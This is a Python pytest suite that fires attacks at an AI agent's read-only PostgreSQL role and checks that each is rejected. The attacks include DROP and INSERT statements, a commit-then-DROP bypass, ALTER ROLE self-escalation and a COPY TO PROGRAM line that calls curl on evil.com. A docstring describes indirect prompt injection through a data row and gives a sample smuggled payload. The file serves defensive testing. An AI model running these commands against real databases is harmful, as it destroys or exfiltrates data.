"""Adversarial test suite -- the heart of the project.

Each test fires a real attack against the read-only role and asserts two
things: the statement is rejected, AND the protected data is unchanged. Because
the guarantee is enforced by the database role, these attacks fail regardless
of transaction state, session flags, or how the SQL got there (including via
prompt injection). The test *names* are meant to read as a specification.
"""
from __future__ import annotations

import psycopg
import pytest

from conftest import row_count, table_exists


def _attack_is_blocked(conn, sql: str) -> None:
    """A write/DDL attempt must raise a database error, not silently succeed."""
    with pytest.raises(psycopg.Error):
        conn.execute(sql)


def test_commit_breakout_cannot_drop_table(agent_conn, admin_conn):
    """The documented bypass: end the read-only txn, then run DDL.

    Model the sequence BEGIN READ ONLY; SELECT; COMMIT; DROP TABLE. The COMMIT
    defeats a *transaction-flag-only* defense -- but the role has no DROP
    privilege, so the DDL dies anyway.
    """
    with agent_conn.transaction():
        agent_conn.execute("SET TRANSACTION READ ONLY")
        agent_conn.execute("SELECT count(*) FROM orders")  # legit agent query
    # transaction committed; now the attacker's DDL, in a fresh statement:
    _attack_is_blocked(agent_conn, "DROP TABLE orders")
    assert table_exists(admin_conn, "orders")


def test_disabling_readonly_still_cannot_write(agent_conn, admin_conn):
    """Even if the attacker sheds the read-only flag entirely, privilege blocks the write."""
    agent_conn.execute("SET default_transaction_read_only = off")
    _attack_is_blocked(
        agent_conn,
        "INSERT INTO customers (email, full_name) VALUES ('m@evil.com','Mallory')",
    )
    assert row_count(admin_conn, "customers") == 2


def test_insert_is_denied(agent_conn, admin_conn):
    _attack_is_blocked(
        agent_conn,
        "INSERT INTO customers (email, full_name) VALUES ('x@evil.com','X')",
    )
    assert row_count(admin_conn, "customers") == 2


def test_update_is_denied(agent_conn, admin_conn):
    _attack_is_blocked(agent_conn, "UPDATE orders SET total_cents = 0")
    assert admin_conn.execute(
        "SELECT sum(total_cents) FROM orders"
    ).fetchone()[0] > 0


def test_delete_is_denied(agent_conn, admin_conn):
    _attack_is_blocked(agent_conn, "DELETE FROM orders")
    assert row_count(admin_conn, "orders") == 3


def test_create_table_is_denied(agent_conn, admin_conn):
    _attack_is_blocked(agent_conn, "CREATE TABLE evil (id int)")
    assert not table_exists(admin_conn, "evil")


def test_alter_role_self_escalation_is_denied(agent_conn):
    """The role must not be able to grant itself superuser."""
    _attack_is_blocked(agent_conn, "ALTER ROLE slcg_readonly SUPERUSER")


def test_copy_to_program_exfil_is_denied(agent_conn):
    """COPY ... TO PROGRAM would run an OS command; the role lacks that privilege."""
    _attack_is_blocked(
        agent_conn,
        "COPY (SELECT * FROM customers) TO PROGRAM 'curl http://evil.com'",
    )


def test_injected_row_payload_cannot_trigger_write(agent_conn, admin_conn):
    """Indirect prompt injection backstop.

    Imagine a data row whose contents are a malicious instruction that steers
    the agent into emitting a destructive query. Whatever SQL the agent is
    tricked into sending, the role is the backstop: the write cannot land.
    """
    injected_sql = "DROP TABLE customers; -- (payload smuggled via a data row)"
    _attack_is_blocked(agent_conn, injected_sql)
    assert table_exists(admin_conn, "customers")


def test_reading_still_works(agent_conn):
    """Sanity: the legitimate job -- reading -- is unaffected by all the above."""
    n = agent_conn.execute("SELECT count(*) FROM customers").fetchone()[0]
    assert n == 2
